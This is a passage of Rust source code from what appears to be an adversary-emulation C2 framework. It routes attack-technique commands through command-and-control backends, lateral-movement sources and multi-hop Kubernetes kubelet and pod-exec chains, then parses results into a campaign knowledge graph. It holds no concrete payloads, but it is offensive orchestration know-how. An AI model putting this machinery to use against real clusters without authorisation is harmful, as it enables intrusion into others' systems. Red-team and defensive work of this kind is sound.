    /// could conflict when both conditions were true.  They are unified here.
    ///
    /// Returns the resolved [`ExecChannel`] so [`route_exec_channel`] can reuse
    /// it without hitting the graph a second time.  Returns `Ok(None)` for
    /// non-lateral TTPs.
    fn resolve_lateral_src(
        &self,
        tactic: &str,
        exec_hint: Option<&str>,
        args: &mut HashMap<String, String>,
    ) -> Result<Option<ExecChannel>, ExecuteActionError> {
        if !is_lateral_movement_tactic(tactic) {
            return Ok(None);
        }

        // Case A: caller explicitly nominated a source that is a known system entity.
        if let Some(hint) = exec_hint {
            if self.get_system_entity(hint).is_some() {
                args.insert("SRC".to_string(), hint.to_string());
                args.insert("src".to_string(), hint.to_string());
                let mut channel = self
                    .resolve_exec_channel(hint)
                    .map_err(ExecuteActionError::NoExecChannel)?;
                channel.exec_target_id = Some(hint.to_string());
                return Ok(Some(channel));
            }
        }

        // Case B: auto-resolve from the graph (no hint, or hint is not a known
        // system entity - treated as a backend ID, which doesn't give us a SRC).
        let ch = self
            .resolve_exec_source()
            .map_err(ExecuteActionError::NoExecChannel)?;
        if let Some(ref src_id) = ch.exec_target_id {
            args.insert("SRC".to_string(), src_id.clone());
            args.insert("src".to_string(), src_id.clone());
        }
        Ok(Some(ch))
    }

    /// Select a C2 backend and return `(backend_id, semantic_target_id, exec_chain, output_transform)`.
    ///
    /// - `semantic_target_id` is always the original `target_id` from the request - used for
    ///   attribution (execution records, effect context `TARGET_ID`, knowledge graph updates).
    /// - `exec_chain` is the ordered list of physical execution hops from the BuiltinC2 entry
    ///   point to the final destination.
    /// - `output_transform` is set when the channel wraps its output (e.g. Ranplant JSON envelope)
    ///   and the raw result must be post-processed before parsers run.
    ///
    /// Client procedures apply their immutable plan first. Host and typed
    /// control procedures retain their existing lifecycle and routing behavior.
    #[allow(clippy::too_many_arguments)]
    fn route_exec_channel(
        &mut self,
        target_id: &str,
        tactic: &str,
        procedure: &mut Procedure,
        args: &HashMap<String, String>,
        execution_semantics: ProcedureExecutionSemantics,
        use_kubeconfig: bool,
        client_plan: Option<ClientExecutionPlan>,
        exec_hint: Option<&str>,
        lateral_src: Option<ExecChannel>,
    ) -> Result<ExecRoute, ExecuteActionError> {
        if let Some(plan) = client_plan {
            return self.route_client_plan(plan, procedure, args);
        }

        if use_kubeconfig && execution_semantics.uses_k8s_auth {
            return Ok(ExecRoute::direct(
                BUILTIN_C2_ID.to_string(),
                target_id.to_string(),
                vec![],
                None,
            ));
        }
        if is_local_control_operation(&procedure.operation) {
            tracing::info!(
                target_id = %target_id,
                operation = ?procedure.operation,
                "routing local control operation via builtin c2"
            );
            return Ok(ExecRoute::direct(
                String::new(),
                target_id.to_string(),
                vec![],
                None,
            ));
        }

        if is_lateral_movement_tactic(tactic) {
            return route_lateral_movement(lateral_src, target_id);
        }

        if let Some(hint) = exec_hint.filter(|s| !s.trim().is_empty()) {
            return self.route_caller_supplied(hint, target_id, procedure, args);
        }

        if needs_remote_channel(procedure, tactic) {
            return self.route_remote(target_id, procedure, args);
        }

        self.route_fallback(target_id)
    }

    /// Apply a previously resolved client plan to a rendered payload. API
    /// addressing and physical channel routing remain separate roles.
    fn route_client_plan(
        &mut self,
        plan: ClientExecutionPlan,
        procedure: &mut Procedure,
        args: &HashMap<String, String>,
    ) -> Result<ExecRoute, ExecuteActionError> {
        let target_id = plan.target_id;
        let Some(channel) = plan.channel else {
            if let Some(system) = plan
                .local_system_id
                .as_deref()
                .and_then(|id| self.get_system_entity(id))
            {
                procedure.command =
                    ground_binaries(&procedure.command, &system.entity().system().binaries);
            }
            return Ok(ExecRoute::direct(
                BUILTIN_C2_ID.to_string(),
                target_id,
                vec![],
                None,
            ));
        };

        let exec_target = channel.exec_target_id.clone().ok_or_else(|| {
            ExecuteActionError::InvariantViolation(
                "source-side execution resolved no physical execution system".to_string(),
            )
        })?;
        tracing::info!(
            target_id = %target_id,
            exec_target = %exec_target,
            backend_id = %channel.backend_id,
            chain = %format_exec_chain(&channel.backend_id, &channel.hops, &exec_target),
            auth_identity_id = ?plan.auth_identity_id,
            "selected client execution route"
        );

        if channel.hops.is_empty() {
            if let Some(source) = self.get_system_entity(&exec_target) {
                procedure.command =
                    ground_binaries(&procedure.command, &source.entity().system().binaries);
            }
            return Ok(ExecRoute::direct(
                channel.backend_id,
                target_id.to_string(),
                vec![exec_target],
                None,
            ));
        }

        let wrap = self.wrap_command_for_hops(
            procedure,
            &channel.hops,
            &exec_target,
            &channel.edges,
            &channel.kubelet_plans,
            args,
        )?;
        let exec_chain = channel
            .hops
            .into_iter()
            .chain(std::iter::once(exec_target))
            .collect();
        Ok(ExecRoute {
            backend_id: channel.backend_id,
            target_id: target_id.to_string(),
            exec_chain,
            output_transform: wrap.output_transform,
            traversal: wrap.traversal,
            inner_command: wrap.inner_command,
            transport_auth_identity_id: wrap.transport_auth_identity_id,
        })
    }

    /// Route to a caller-supplied system entity or C2 backend ID.
    ///
    /// If the hint resolves to a known system entity, or looks like an entity ID
    /// (starts with `ns/` or `node/` - handles stale/merged pod references),
    /// it becomes the exec entity via the builtin C2.  Otherwise it is treated as
    /// an explicit C2 backend ID and the logical target is kept as the exec entity.
    ///
    fn route_caller_supplied(
        &self,
        hint: &str,
        target_id: &str,
        procedure: &mut Procedure,
        args: &HashMap<String, String>,
    ) -> Result<ExecRoute, ExecuteActionError> {
        let hint_is_exec_entity = self.get_system_entity(hint).is_some()
            || hint.starts_with("ns/")
            || hint.starts_with("node/");

        if hint_is_exec_entity {
            let target_is_pod = self.entities.contains::<Pod>(&EntityId::new(target_id));

            // For Pod targets, a caller-supplied system is a source from which
            // to reach that target.
            if hint != target_id && target_is_pod {
                let ch = self
                    .resolve_exec_channel_from_source_inner(hint, target_id)
                    .map_err(ExecuteActionError::NoExecChannel)?;

                let exec_target = ch
                    .exec_target_id
                    .clone()
                    .unwrap_or_else(|| target_id.to_string());

                tracing::info!(
                    logical_target = %target_id,
                    selected_source = %hint,
                    backend_id = %ch.backend_id,
                    chain = %format_exec_chain(ch.backend_id.as_str(), &ch.hops, exec_target.as_str()),
                    "using caller-supplied exec source as route origin"
                );

                if ch.hops.is_empty() {
                    if exec_target == hint {
                        return Ok(ExecRoute::direct(
                            ch.backend_id,
                            target_id.to_string(),
                            vec![hint.to_string()],
                            None,
                        ));
                    }
                    let wrap = self.wrap_command_for_hops(
                        procedure,
                        &[hint.to_string()],
                        exec_target.as_str(),
                        &ch.edges,
                        &ch.kubelet_plans,
                        args,
                    )?;
                    return Ok(ExecRoute {
                        backend_id: ch.backend_id,
                        target_id: target_id.to_string(),
                        exec_chain: vec![hint.to_string(), exec_target],
                        output_transform: wrap.output_transform,
                        traversal: wrap.traversal,
                        inner_command: wrap.inner_command,
                        transport_auth_identity_id: wrap.transport_auth_identity_id,
                    });
                }

                let wrap = self.wrap_command_for_hops(
                    procedure,
                    &ch.hops,
                    exec_target.as_str(),
                    &ch.edges,
                    &ch.kubelet_plans,
                    args,
                )?;
                let exec_chain: Vec<String> = ch
                    .hops
                    .iter()
                    .cloned()
                    .chain(std::iter::once(exec_target))
                    .collect();

                return Ok(ExecRoute {
                    backend_id: ch.backend_id,
                    target_id: target_id.to_string(),
                    exec_chain,
                    output_transform: wrap.output_transform,
                    traversal: wrap.traversal,
                    inner_command: wrap.inner_command,
                    transport_auth_identity_id: wrap.transport_auth_identity_id,
                });
            }

            // For non-system semantic targets such as ServiceAccounts, the
            // selected system is the physical destination of the command. It
            // must be reached through its known execution channel, rather than
            // assuming BuiltinC2 can exec into it directly. This preserves RCE
            // and other non-kubectl routes into a compromised workload.
            if !target_is_pod {
                let ch = self
                    .resolve_exec_channel(hint)
                    .map_err(ExecuteActionError::NoExecChannel)?;
                let exec_target = ch
                    .exec_target_id
                    .clone()
                    .unwrap_or_else(|| hint.to_string());

                if ch.hops.is_empty() {
                    if let Some(sys) = self.get_system_entity(&exec_target) {
                        procedure.command =
                            ground_binaries(&procedure.command, &sys.entity().system().binaries);
                    }
                    return Ok(ExecRoute::direct(
                        ch.backend_id,
                        target_id.to_string(),
                        vec![exec_target],
                        None,
                    ));
                }

                let wrap = self.wrap_command_for_hops(
                    procedure,
                    &ch.hops,
                    &exec_target,
                    &ch.edges,
                    &ch.kubelet_plans,
                    args,
                )?;
                let exec_chain: Vec<String> = ch
                    .hops
                    .iter()
                    .cloned()
                    .chain(std::iter::once(exec_target))
                    .collect();
                return Ok(ExecRoute {
                    backend_id: ch.backend_id,
                    target_id: target_id.to_string(),
                    exec_chain,
                    output_transform: wrap.output_transform,
                    traversal: wrap.traversal,
                    inner_command: wrap.inner_command,
                    transport_auth_identity_id: wrap.transport_auth_identity_id,
                });
            }

            let backend_id = self
                .resolve_exec_channel(hint)
                .map_err(ExecuteActionError::NoExecChannel)?
                .backend_id;
            tracing::info!(
                logical_target = %target_id,
                selected_source = %hint,
                backend_id = %backend_id,
                chain = %format_exec_chain(&backend_id, &[], hint),
                "using caller-supplied exec source entity"
            );
            // The selected system is also the physical destination for this
            // direct Pod execution, so use its resolved binary paths.
            if let Some(sys) = self.get_system_entity(hint) {
                procedure.command =
                    ground_binaries(&procedure.command, &sys.entity().system().binaries);
            }
            Ok(ExecRoute::direct(
                backend_id,
                target_id.to_string(),
                vec![hint.to_string()],
                None,
            ))
        } else {
            tracing::info!(
                target_id = %target_id,
                backend_id = %hint,
                chain = %format_exec_chain(hint, &[], target_id),
                "using caller-supplied exec backend"
            );
            Ok(ExecRoute::direct(
                hint.to_string(),
                target_id.to_string(),
                vec![target_id.to_string()],
                None,
            ))
        }
    }

    /// Route through a graph-resolved exec channel, wrapping the command for
    /// any intermediate hops.
    ///
    /// The chain's first element is what BuiltinC2 directly execs into (first hop for
    /// multi-hop paths), and the last element is the final pod where the command runs.
    fn route_remote(
        &mut self,
        target_id: &str,
        procedure: &mut Procedure,
        args: &HashMap<String, String>,
    ) -> Result<ExecRoute, ExecuteActionError> {
        let ch = self
            .resolve_exec_channel(target_id)
            .map_err(ExecuteActionError::NoExecChannel)?;
        let exec_target = ch
            .exec_target_id
            .clone()
            .unwrap_or_else(|| target_id.to_string());

        tracing::warn!(
            target_id = %target_id,
            exec_target = %exec_target,
            "resolved exec channel for action target",
        );
        tracing::info!("channel backend: {}, hops: {:?}", ch.backend_id, ch.hops);
        tracing::info!(
            target_id = %target_id,
            backend_id = %ch.backend_id,
            chain = %format_exec_chain(ch.backend_id.as_str(), &ch.hops, exec_target.as_str()),
            "selected remote execution chain"
        );

        if ch.hops.is_empty() {
            // Direct path: C2 can reach the target without any hop.
            // Resolve through the canonical system abstraction. Callback systems
            // are commonly promoted or merged into Pods, so an exact Pod lookup
            // can miss the surviving entity even though the session and binary
            // facts remain reachable through an alias.
            if let Some(system) = self.get_system_entity(&exec_target) {
                procedure.command =
                    ground_binaries(&procedure.command, &system.entity().system().binaries);
            }
            Ok(ExecRoute::direct(
                ch.backend_id,
                target_id.to_string(),
                vec![exec_target.clone()],
                None,
            ))
        } else {
            let wrap = self.wrap_command_for_hops(
                procedure,
                &ch.hops,
                exec_target.as_str(),
                &ch.edges,
                &ch.kubelet_plans,
                args,
            )?;
            let exec_chain: Vec<String> = ch
                .hops
                .iter()
                .cloned()
                .chain(std::iter::once(exec_target))
                .collect();
            Ok(ExecRoute {
                backend_id: ch.backend_id,
                target_id: target_id.to_string(),
                exec_chain,
                output_transform: wrap.output_transform,
                traversal: wrap.traversal,
                inner_command: wrap.inner_command,
                transport_auth_identity_id: wrap.transport_auth_identity_id,
            })
        }
    }

    /// Safety fallback: pod targets get an in-cluster execution source when no
    /// explicit channel was selected; all other targets get an empty backend
    /// (the C2 side will execute directly against the target).
    fn route_fallback(&self, target_id: &str) -> Result<ExecRoute, ExecuteActionError> {
        let target_eid = EntityId::new(target_id);
        if self.entities.contains::<Pod>(&target_eid) {
            tracing::warn!(
                target_id = %target_id,
                "no explicit exec channel selected for pod target; falling back to in-cluster source"
            );
            let ch = self
                .resolve_exec_source()
                .map_err(ExecuteActionError::NoExecChannel)?;
            let exec_entity = ch.exec_target_id.unwrap_or_else(|| target_id.to_string());
            tracing::info!(
                target_id = %target_id,
                selected_source = %exec_entity,
                backend_id = %ch.backend_id,
                chain = %format_exec_chain(ch.backend_id.as_str(), &ch.hops, exec_entity.as_str()),
                "pod fallback source selected"
            );
            Ok(ExecRoute::direct(
                ch.backend_id,
                target_id.to_string(),
                vec![exec_entity],
                None,
            ))
        } else {
            Ok(ExecRoute::direct(
                String::new(),
                target_id.to_string(),
                vec![],
                None,
            ))
        }
    }

    /// Assemble the traversal breakdown for a routed command, for display in the
    /// operation timeline. The chain always begins with the C2 entry hop
    /// (C2 → first system), so a direct single-hop command (e.g. a pod-exec the
    /// backend performs) is shown consistently with a multi-system pivot.
    ///
    /// Returns `None` only for local C2-side commands that don't run on any
    /// remote system.
    fn build_command_traversal(
        &self,
        route: &ExecRoute,
        final_command: &str,
    ) -> Option<CommandTraversal> {
        // A command tunneling over an established session: replay the full path
        // captured when the session was set up, with this command as the inner.
        if route.traversal.is_empty() {
            if let Some(hops) = self.session_traversals.get(&route.backend_id) {
                return Some(CommandTraversal {
                    hops: hops.clone(),
                    inner_command: final_command.to_string(),
                    warnings: self.route_warnings(route),
                });
            }
        }

        // Local C2-side command (empty backend / no exec chain) - nothing runs
        // on a remote system, so there is no traversal to show.
        let first = route.exec_chain.first()?;
        if route.backend_id.is_empty() {
            return None;
        }

        // C2 entry hop (C2 → first system), then the system-to-system graph hops
        // captured by `wrap_command_for_hops` (empty for a direct command).
        let mut hops = Vec::with_capacity(route.traversal.len() + 1);
        hops.push(TraversalHop {
            from_id: route.backend_id.clone(),
            to_id: first.clone(),
            relation: entry_relation(&route.backend_id, first).to_string(),
            envelope: None,
            embedded_command: None,
            command: final_command.to_string(),
        });
        hops.extend(route.traversal.iter().cloned());

        let inner_command = if route.inner_command.is_empty() {
            // Direct command: the bare command runs on the target itself.
            final_command.to_string()
        } else {
            route.inner_command.clone()
        };
        Some(CommandTraversal {
            hops,
            inner_command,
            warnings: self.route_warnings(route),
        })
    }

    fn route_warnings(&self, route: &ExecRoute) -> Vec<RouteWarning> {
        let exec_target = route
            .exec_chain
            .last()
            .map(String::as_str)
            .unwrap_or(route.target_id.as_str());

        if self.has_broken_exec_edge_into(exec_target) && !route.backend_id.starts_with("session/")
        {
            vec![RouteWarning::broken_session_skipped()]
        } else {
            Vec::new()
        }
    }

    /// Whether any incoming exec-channel edge into `target_id` is currently
    /// marked broken. Used only to attach a structured route warning.
    fn has_broken_exec_edge_into(&self, target_id: &str) -> bool {
        let eid = EntityId::new(target_id);
        self.graph
            .incoming(&eid)
            .into_iter()
            .any(|(_, d)| d.is_exec_channel && d.broken)
    }

    /// Wrap `procedure.command` through each hop in reverse order so BuiltinC2
    /// can exec into the first hop and the nested command traverses the rest of
    /// the chain to the final execution target.
    ///
    /// Returns the `OutputTransform` required to decode the raw output (if any),
    /// the bare inner command as it runs on the final target, and the
    /// system-to-system [`TraversalHop`] breakdown (excluding the C2 entry hop,
    /// which is prepended uniformly in `build_command_traversal`).
    /// Currently only `kubelet-pod-exec` hops produce wrapped output (Ranplant JSON envelope).
    fn wrap_command_for_hops(
        &self,
        procedure: &mut Procedure,
        hops: &[String],
        exec_target: &str,
        selected_edges: &[cortex::SelectedExecEdge],
        kubelet_plans: &[super::KubeletExecPlan],
        _args: &HashMap<String, String>,
    ) -> Result<HopWrap, ExecuteActionError> {
        let full_chain: Vec<&str> = hops
            .iter()
            .map(String::as_str)
            .chain(std::iter::once(exec_target))
            .collect();

        if selected_edges.len() + 1 != full_chain.len()
            || selected_edges.iter().enumerate().any(|(i, edge)| {
                edge.source.0 != full_chain[i]
                    || edge.target.0 != full_chain[i + 1]
                    || !self.graph.validate_selected_edge(edge)
                    || !edge.data.is_realizable(&edge.target)
            })
        {
            return Err(ExecuteActionError::InvariantViolation(
                "selected execution transport changed or does not match the planned chain".into(),
            ));
        }
        for plan in kubelet_plans {
            if self
                .plan_kubelet_pair(
                    &EntityId::new(&plan.source_id),
                    &EntityId::new(&plan.node_id),
                    &EntityId::new(&plan.pod_id),
                )
                .as_ref()
                != Some(plan)
            {
                return Err(ExecuteActionError::InvariantViolation(
                    "selected kubelet realization changed after execution planning".into(),
                ));
            }
        }

        let mut output_transform: Option<OutputTransform> = None;
        let mut transport_auth_identity_id: Option<String> = None;
        // Hops are recorded innermost-first as the loop wraps from the inside
        // out; reversed and prefixed with the C2 entry hop before returning.
        let mut traversal: Vec<TraversalHop> = Vec::new();
        let mut inner_command = String::new();

        // Wrap from innermost (last pair) to outermost (second pair;
        // hops[0] is handled by BuiltinC2 itself).
        for i in (1..full_chain.len()).rev() {
            let src = full_chain[i - 1];
            let tgt = full_chain[i];

            // Ground all command-name occurrences in the inner command against
            // the target system's binary map before embedding it in the envelope.
            if let Some(sys) = self
                .get_system_entity(tgt)
                .filter(|_| selected_edges[i - 1].data.grants_target_execution())
            {
                procedure.command =
                    ground_binaries(&procedure.command, &sys.entity().system().binaries);
            }

            // The first iteration handles the innermost pair; the freshly
            // grounded command is what physically runs on the final target.
            if i == full_chain.len() - 1 {
                inner_command = procedure.command.clone();
            }

            let d = &selected_edges[i - 1].data;
            let rel = ran_domain::RelationSummary {
                name: d.relation_name.clone(),
                source_id: src.to_string(),
                target_id: tgt.to_string(),
                is_exec_channel: true,
                envelope: d.envelope.clone(),
                output_transform: d.output_transform.clone(),
                weight: d.weight,
                session_id: d.session_id.clone(),
                broken: d.broken,
            };
            let hop_relation = rel.name.clone();
            let hop_envelope = rel.envelope.clone();
            if let Some(transform) = d.realization_output_transform() {
                if output_transform.is_some() {
                    return Err(ExecuteActionError::InvariantViolation(
                        "selected route requires unsupported output-transform composition".into(),
                    ));
                }
                output_transform = Some(transform);
            }
            let wrapped_command = if rel.name == "kubelet-pod-exec" && rel.envelope.is_none() {
                if i <= 1 || selected_edges[i - 2].data.relation_name != "kubelet-exec" {
                    return Err(ExecuteActionError::InvariantViolation(
                        "kubelet sink has no selected transit transport".into(),
                    ));
                }
                procedure.command.clone()
            } else if rel.name == "kubelet-exec" && rel.envelope.is_none() {
                let sink = selected_edges
                    .get(i)
                    .filter(|edge| edge.data.relation_name == "kubelet-pod-exec")
                    .ok_or_else(|| {
                        ExecuteActionError::InvariantViolation(
                            "selected kubelet source has no Pod sink".into(),
                        )
                    })?;
                let plan = kubelet_plans
                    .iter()
                    .find(|plan| {
                        plan.source_id == src && plan.node_id == tgt && plan.pod_id == sink.target.0
                    })
                    .ok_or_else(|| {
                        ExecuteActionError::InvariantViolation(
                            "selected kubelet pair has no typed realization".into(),
                        )
                    })?;
                if let Some(identity) = &plan.auth_identity_id {
                    if transport_auth_identity_id
                        .as_ref()
                        .is_some_and(|selected| selected != identity)
                    {
                        return Err(ExecuteActionError::InvariantViolation(
                            "selected route consumes multiple transport authentication identities"
                                .into(),
                        ));
                    }
                    transport_auth_identity_id = Some(identity.clone());
                }
                plan.render(&procedure.command)
                    .map_err(ExecuteActionError::InvalidInput)?
            } else {
                rel.wrap_command(&procedure.command)
            };
            let embedded_command = hop_envelope
                .as_deref()
                .and_then(|envelope| rendered_envelope_payload(envelope, &wrapped_command));
            procedure.command = wrapped_command;

            // After wrapping, ground the outer tool (first word of the wrapped
            // command) against the source system's binary map.
            if let Some(sys) = self
                .get_system_entity(src)
                .filter(|_| i == 1 || selected_edges[i - 2].data.grants_target_execution())
            {
                procedure.command =
                    ground_binary_in_cmd(&procedure.command, &sys.entity().system().binaries);
            }

            // Record this hop with the command `src` runs to reach `tgt`. The
            // snapshot is taken before any outer layer wraps it further.
            traversal.push(TraversalHop {
                from_id: src.to_string(),
                to_id: tgt.to_string(),
                relation: hop_relation,
                envelope: hop_envelope,
                embedded_command,
                command: procedure.command.clone(),
            });
        }

        // Loop recorded the system-to-system hops innermost-first; flip to
        // outermost-first so the timeline reads first-system → … → target. The
        // C2 entry hop (C2 → first system) is prepended later, uniformly for
        // both direct and multi-hop commands, in `build_command_traversal`.
        traversal.reverse();

        Ok(HopWrap {
            output_transform,
            traversal,
            inner_command,
            transport_auth_identity_id,
        })
    }

    /// Apply the non-graph writes described by a parsed effect. Graph facts
    /// remain in `ParsedEffect::updates` so this pipeline can merge them, run
    /// the inference fixpoint, and commit them as one batch.
    pub(crate) fn apply_parsed_effect(&mut self, parsed: &mut ParsedEffect) {
        for file in parsed.captured_files.drain(..) {
            self.store_file_content(file.path, file.content);
        }
        for update in parsed.system_updates.drain(..) {
            if let Ok(written) = self.apply_system_update(&update.target_id, &update.updates) {
                if update.count_in_audit {
                    parsed.audit.inferred_facts_written += written;
                }
            }
        }
    }

    pub fn on_ttp_executed(
        &mut self,
        cmd: &ExecTtp,
        event: &TtpExecuted,
    ) -> Result<TtpExecutionProcessing, ExecuteActionError> {
        self.on_ttp_executed_with_outcome(cmd, event, false)
    }

    fn record_missing_binary(&mut self, cmd: &ExecTtp, attempted: Option<&str>) {
        // A routed shell result does not identify the stage that produced it.
        // Even a name matching the outer wrapper can come from the payload or
        // an intermediate host. Never turn this ambiguous output into a host
        // fact. The chain check also protects records predating transport
        // provenance. Resume attribution only with explicit failure-stage data.
        if cmd.transport_environment.is_some() || cmd.exec_chain.len() > 1 {
            tracing::debug!("skipping missing-binary evidence for an uncertain failure stage");
            return;
        }
        let binary = attempted
            .and_then(binary_map_key)
            .map(str::to_string)
            .or_else(|| procedure_binary_name(&cmd.procedure));
        let Some(binary) = binary else {
            return;
        };

        let system_id = self.execution_system_id(cmd).map(str::to_string);
        let Some(system_id) = system_id else {
            return;
        };

        let current = self
            .get_system_entity(&system_id)
            .map(|system| system.entity().system().has_binary(&binary))
            .unwrap_or(BinaryPresence::Unknown);
        if !missing_binary_invalidates_presence(&current, attempted) {
            tracing::warn!(
                binary,
                attempted = attempted.unwrap_or("unknown"),
                known_presence = ?current,
                "retaining known binary path after contradictory missing-tool report"
            );
            return;
        }

        let absent_update = SystemFieldUpdates {
            binaries: std::collections::HashMap::from([(binary.to_string(), String::new())]),
            ..Default::default()
        };
        let _ = self.apply_system_update(&system_id, &absent_update);
    }

    /// Execution evidence belongs to the physical environment. A native API
    /// response says nothing about binaries or process state on its resource.
    fn execution_system_id<'a>(&self, cmd: &'a ExecTtp) -> Option<&'a str> {
        cmd.execution_environment
            .as_ref()?
            .system_id
            .as_deref()
            .filter(|id| self.get_system_entity(id).is_some())
    }

    /// Process a C2 result and retain whether it completed with an operational
    /// limitation. The plain [`Campaign::on_ttp_executed`] entry point keeps
    /// existing callers as ordinary full-success processing.
    pub fn on_ttp_executed_with_outcome(
        &mut self,
        cmd: &ExecTtp,
        event: &TtpExecuted,
        partial: bool,
    ) -> Result<TtpExecutionProcessing, ExecuteActionError> {
        // Partial is a qualified success, never a second kind of failure.
        let partial = partial && event.success;
        let mut updates = FactsUpdate::default();
        let mut parse_audits = Vec::new();

        // If the procedure or channel wrapped its output, unwrap it here before
        // any failure or effect parser sees the result.
        let event_owned;
        let event: &TtpExecuted = if let Some(transform) = cmd
            .output_transform
            .as_ref()
            .filter(|_| event.success && !event.results.is_empty())
        {
            let (unwrapped, err) = match transform {
                OutputTransform::JsonEnvelope => {
                    crate::output_parsers::unwrap_kubelet_json_response(&event.results[0])
                }
                OutputTransform::JsonField { field } => {
                    crate::output_parsers::unwrap_json_field_response(&event.results[0], field)
                }
            };
            let mut patched = event.clone();
            patched.results[0] = unwrapped;
            if let Some(msg) = err {
                patched.success = false;
                patched.fail_reason = msg;
            }
            event_owned = patched;
            &event_owned
        } else {
            event
        };

        if !event.success {
            let classified = classify_failure(cmd, event);
            parse_audits.push(build_parse_audit(
                FAILURE_ANALYZER_EFFECT_ID,
                cmd,
                event,
                classified.parse_result,
                &classified.detail,
                0,
            ));

            // If the binary was not found, record it as Absent in the system's
            // binary map so the procedure selector can automatically fall back to
            // an alternative procedure next time.
            //
            // Prefer the name extracted from the error output (more reliable when
            // the procedure runs a wrapper that calls a different binary), then
            // fall back to the procedure's declared tool name.
            if classified.is_binary_missing {
                self.record_missing_binary(cmd, classified.extracted_binary.as_deref());
            }

            self.parse_audits.extend(parse_audits.clone());
            self.append_execution_record(ExecutionRecord::from_execution(cmd, event));
            self.complete_open_step(&cmd.id);
            return Ok(TtpExecutionProcessing {
                updates,
                discovered_relations: Vec::new(),
                parse_audits,
                effective_success: false,
                effective_fail_reason: event.fail_reason.clone(),
                effective_partial: false,
            });
        }

        // Some transports report success even when the command failed and
        // emitted a recognizable error on stdout/stderr. Detect that before
        // inference so a failed exploit cannot create an execution edge.
        if let Some(early_failure) = detect_failure_signature(cmd, event) {
            if early_failure.is_binary_missing {
                self.record_missing_binary(cmd, early_failure.extracted_binary.as_deref());
            }
            let parse_audits = vec![build_parse_audit(
                FAILURE_ANALYZER_EFFECT_ID,
                cmd,
                event,
                early_failure.parse_result,
                &early_failure.detail,
                0,
            )];
            self.parse_audits.extend(parse_audits.clone());
            let mut record = ExecutionRecord::from_execution(cmd, event);
            record.success = false;
            record.partial = false;
            record.fail_reason = early_failure.detail.clone();
            self.append_execution_record(record);
            self.complete_open_step(&cmd.id);
            return Ok(TtpExecutionProcessing {
                updates: FactsUpdate::default(),
                discovered_relations: Vec::new(),
                parse_audits,
                effective_success: false,
                effective_fail_reason: early_failure.detail,
                effective_partial: false,
            });
        }

        // Build the effect-parsing context: start with the TTP args and add
        // PROCEDURE_CMD so relation-effect handlers (e.g. rce.can-exec) that
        // need the executed command template can read it without special-casing.
        // Resource effects retain TARGET_ID. Physical `sys` effects use a
        // separate, reserved EXECUTOR_ID derived only from persisted provenance.
        let mut effect_ctx = cmd.args.clone();
        effect_ctx
            .entry("PROCEDURE_CMD".to_string())
            .or_insert_with(|| cmd.procedure.command.clone());
        effect_ctx
            .entry("TARGET_ID".to_string())
            .or_insert_with(|| cmd.target_id.clone());
        effect_ctx.remove("EXECUTOR_ID");
        if let Some(executor) = crate::output_parsers::resolve_executor_id(self, cmd) {
            effect_ctx.insert("EXECUTOR_ID".into(), executor);
        }
        // TARGET_NODE_ID is the entity ID of the node the executing pod runs on.
        // Host context is reserved provenance, never submitted action metadata.
        // Remove it even when the executor or its physical host is unknown.
        effect_ctx.remove("TARGET_NODE_ID");
        effect_ctx.remove("TARGET_NODE_AUTHORITATIVE");
        // Used by container.escape effects.
        // Resolution order:
        //   1. pod.node_name (set when the pod was parsed from the K8s API)
        //   2. runs-on graph edge from the pod (set when a RunsOn relation exists)
        if let Some(executor_id) = effect_ctx.get("EXECUTOR_ID") {
            if let Some(CampaignSystemEntityRef::Pod(pod)) = self.get_system_entity(executor_id) {
                let from_node_name = pod.node_name.is_some();
                let node_id = pod
                    .node_name
                    .as_ref()
                    .map(|n| format!("node/{}", n))
                    .or_else(|| {
                        let executor_eid = EntityId::new(executor_id);
                        let hosts = self
                            .graph
                            .targets_of(&executor_eid, ran_domain::RunsOn::RELATION_NAME);
                        // Conflicting host evidence must not be resolved by
                        // relation insertion order.
                        match hosts.as_slice() {
                            [host] if self.entities.contains::<K8sNode>(host) => {
                                Some(host.0.clone())
                            }
                            _ => None,
                        }
                    });
                if let Some(node_id) = node_id {
                    effect_ctx.insert("TARGET_NODE_ID".to_string(), node_id);
                    if from_node_name {
                        effect_ctx.insert("TARGET_NODE_AUTHORITATIVE".to_string(), "true".into());
                    }
                }
            }
        }

        for effect in &cmd.ttp.effects {
            if let Some(mut parsed_output) = parse_output_effect(self, effect, cmd, event) {
                self.apply_parsed_effect(&mut parsed_output);
                updates.merge(parsed_output.updates);
                parse_audits.push(parsed_output.audit);
                continue;
            }

            let (_, effect_expression) = crate::output_parsers::split_effect_subject(effect);
            match parse_effect_with_status(effect_expression, &effect_ctx) {
                Ok(parsed_structural) if parsed_structural.handled => {
                    let facts_written = parsed_structural.updates.new_entities.len()
                        + parsed_structural.updates.new_relations.len();
                    updates.merge(parsed_structural.updates);
                    parse_audits.push(build_parse_audit(
                        effect,
                        cmd,
                        event,
                        ParseResult::Parsed,
                        "parsed by structural effect handler",
                        facts_written,
                    ));
                }
                Ok(_) => {
                    parse_audits.push(build_no_parser_audit(effect, cmd, event));
                }
                Err(err) => {
                    parse_audits.push(build_parse_audit(
                        effect,
                        cmd,
                        event,
                        ParseResult::ParserBug,
                        &err,
                        0,
                    ));
                }
            }
        }

        // Record binary presence before running the fixpoint so that rules like
        // KubeletExecSourceRule can see the updated binary map in campaign state.
        // Only records if currently Unknown - preserves more precise paths set by
        // sys.has-binary(${OUTPUT}) or from a real parser.
        if let Some(tool) = cmd
            .execution_environment
            .as_ref()
            .and_then(|environment| environment.tool.as_deref())
        {
            let system_id = self.execution_system_id(cmd);

            if let Some(id) = system_id {
                let already_known = self
                    .get_system_entity(id)
                    .map(|e| e.entity().system().has_binary(tool) != BinaryPresence::Unknown)
                    .unwrap_or(false);

                if !already_known {
                    let binary_updates = SystemFieldUpdates {
                        binaries: std::collections::HashMap::from([(
                            tool.to_string(),
                            tool.to_string(),
                        )]),
                        ..Default::default()
                    };
                    let _ = self.apply_system_update(id, &binary_updates);
                }
            }
        }

        // A successful command execution on a pod is direct evidence that the
        // pod is currently running. Emit an in-flight pod update before the
        // rule fixpoint so `KubeletExecSourceRule` can qualify it.
        let exec_system_id = self.execution_system_id(cmd);

        if let Some(system_id) = exec_system_id {
            if let Some(CampaignSystemEntityRef::Pod(pod)) = self.get_system_entity(system_id) {
                if !pod.is_running {
                    let mut running_pod = pod.clone();
                    running_pod.is_running = true;
                    updates.new_entities.push(Box::new(running_pod));
                }
            }
        }

        // Detect when a TTP ran against an IP-placeholder pod and the output
        // revealed the real pod identity (e.g. via a service-account token).
        // Record the alias so apply_facts can transplant all relations.
        self.detect_pod_identity_merge(cmd, &mut updates);

